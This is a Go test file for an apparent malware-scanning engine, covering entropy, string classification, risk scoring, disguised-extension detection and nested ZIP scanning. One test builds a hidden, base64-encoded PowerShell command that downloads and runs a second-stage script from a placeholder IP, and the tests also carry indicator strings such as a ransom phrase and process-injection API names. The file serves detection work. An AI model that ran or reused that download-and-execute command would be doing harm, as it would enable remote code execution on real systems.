package engine

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"strings"
	"testing"
	"unicode/utf16"

	"dissect/internal/entropy"
	"dissect/internal/model"
	"dissect/internal/rules"
	"dissect/internal/score"
	"dissect/internal/strs"
)

func TestEntropyBounds(t *testing.T) {
	zeros := make([]byte, 1024)
	if e := entropy.Shannon(zeros); e != 0 {
		t.Fatalf("zeros entropy = %f, want 0", e)
	}
	all := make([]byte, 256)
	for i := range all {
		all[i] = byte(i)
	}
	if e := entropy.Shannon(all); e < 7.99 || e > 8.01 {
		t.Fatalf("uniform byte entropy = %f, want ~8.0", e)
	}
}

func TestStringsClassify(t *testing.T) {
	cases := map[string]string{
		"http://185.10.20.30/gate.php":                                 "url",
		"Software\\Microsoft\\Windows\\CurrentVersion\\Run":            "regkey",
		"powershell -enc SQBFAFgA":                                     "cmd",
		"185.10.20.30":                                                 "ipv4",
		"your files have been encrypted":                               "ransom",
		"RtlRegisterFeatureConfigurationChangeNotification":            "",
		"RtlUnregisterFeatureConfigurationChangeNotification":          "",
		`    version="5.1.0.0"`:                                        "",
		`            version="6.0.0.0"`:                                "",
		`j:\&`:                                                         "",
		`: :$:(:,:0:4:8:<:@:D:H:L:P:T:X:\:`:                            "",
		`*godebugs.Info`:                                               "",
		`C:\Windows\System32\cmd.exe`:                                  "path",
		"U29tZUxvbmc3QmFzZTY0RW5jb2RlZFN0cmluZ1dpdGhEaWdpdHMxMjM0NTY=": "base64",
	}
	for in, want := range cases {
		if got := strs.Classify(in); got != want {
			t.Errorf("Classify(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestRulesAndScore(t *testing.T) {
	rs, err := rules.LoadDefault()
	if err != nil {
		t.Fatalf("LoadDefault: %v", err)
	}
	if len(rs) < 8 {
		t.Fatalf("expected at least 8 default rules, got %d", len(rs))
	}

	rep := &model.Report{
		Imports: []model.Import{
			{Library: "KERNEL32.dll", Name: "VirtualAllocEx"},
			{Library: "KERNEL32.dll", Name: "WriteProcessMemory"},
			{Library: "KERNEL32.dll", Name: "CreateRemoteThread"},
		},
		Strings: []model.StringMatch{
			{Value: `Software\Microsoft\Windows\CurrentVersion\Run`, Offset: 0x1200},
		},
		Packers: []string{"UPX"},
		Sections: []model.Section{
			{Name: ".upx1", Permissions: "RWX", Entropy: 7.92, RawOffset: 0x400},
		},
	}

	rep.Findings = rules.Evaluate(rs, rep)
	sc, v := score.Compute(rep)
	if sc < 70 || v != model.VerdictHighRisk {
		t.Fatalf("expected HIGH RISK (>=70), got %s (%d), findings=%+v", v, sc, rep.Findings)
	}
}

func TestUnverifiedSecurityDirGetsNoDiscount(t *testing.T) {
	base := &model.Report{
		Header:   model.HeaderInfo{HasSecurityDir: true, IsSigned: false},
		Findings: []model.Finding{{ID: "x", Category: "injection", Weight: 50}},
	}
	sc, _ := score.Compute(base)
	if sc != 45 {
		// categoryCap is 45; unverified security dir must NOT discount 45 down to 36.
		t.Fatalf("expected score 45 (no discount for unverified security dir), got %d", sc)
	}

	verified := &model.Report{
		Header:   model.HeaderInfo{HasSecurityDir: true, IsSigned: true},
		Findings: []model.Finding{{ID: "x", Category: "injection", Weight: 50}},
	}
	scV, _ := score.Compute(verified)
	if scV != 36 {
		t.Fatalf("expected score 36 (20%% discount for verified signature), got %d", scV)
	}
}

func TestUnknownFormatSafe(t *testing.T) {
	rep := ScanBytes("hello.txt", []byte("just plain text"), Options{})
	if rep.Format != model.FormatUnknown {
		t.Fatalf("got format %s, want UNKNOWN", rep.Format)
	}
}

func TestExtensionMagicMismatch(t *testing.T) {
	// Disguised PDF that is really an executable format
	f := checkExtensionMismatch("invoice.pdf", model.FormatPE)
	if f == nil || f.ID != "ext-magic-mismatch" || f.Severity != model.SeverityHigh {
		t.Fatalf("expected high ext-magic-mismatch for invoice.pdf as PE, got %+v", f)
	}
	// Legitimate files must not trigger
	if f := checkExtensionMismatch("notepad.exe", model.FormatPE); f != nil {
		t.Errorf("unexpected mismatch for notepad.exe: %+v", f)
	}
	if f := checkExtensionMismatch("python-3.1.amd64.msi", model.FormatOLE); f != nil {
		t.Errorf("unexpected mismatch for .msi: %+v", f)
	}
	if f := checkExtensionMismatch("report.docx", model.FormatZIP); f != nil {
		t.Errorf("unexpected mismatch for .docx: %+v", f)
	}
	if f := checkExtensionMismatch("libc.so.6", model.FormatELF); f != nil {
		t.Errorf("unexpected mismatch for libc.so.6: %+v", f)
	}
}

func TestRecursiveZIPAndEncodedPayloadEndToEnd(t *testing.T) {
	payload := "IEX (New-Object Net.WebClient).DownloadString('http://185.10.20.30/stage2.ps1')"
	u := utf16.Encode([]rune(payload))
	raw := make([]byte, len(u)*2)
	for i, c := range u {
		binary.LittleEndian.PutUint16(raw[i*2:i*2+2], c)
	}
	b64 := base64.StdEncoding.EncodeToString(raw)
	ps1 := "powershell.exe -w hidden -enc " + b64

	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, err := zw.Create("update.ps1")
	if err != nil {
		t.Fatal(err)
	}
	_, _ = w.Write([]byte(ps1))
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}

	rep := ScanBytes("bundle.zip", buf.Bytes(), Options{})
	if len(rep.Children) != 1 || rep.Children[0].Path != "update.ps1" {
		t.Fatalf("expected nested child update.ps1, got %+v", rep.Children)
	}
	if len(rep.Decoded) != 1 || !strings.Contains(rep.Decoded[0].Decoded, "stage2.ps1") {
		t.Fatalf("expected bubbled decoded payload, got %+v", rep.Decoded)
	}
	if rep.Verdict != model.VerdictHighRisk {
		t.Errorf("expected HIGH RISK for zip with nested encoded PS dropper, got %s (%d), findings=%+v", rep.Verdict, rep.Score, rep.Findings)
	}
	foundExplain := false
	for _, f := range rep.Findings {
		if f.Explanation != "" {
			foundExplain = true
			break
		}
	}
	if !foundExplain {
		t.Errorf("expected plain-English Explanation attached to findings, got %+v", rep.Findings)
	}
}
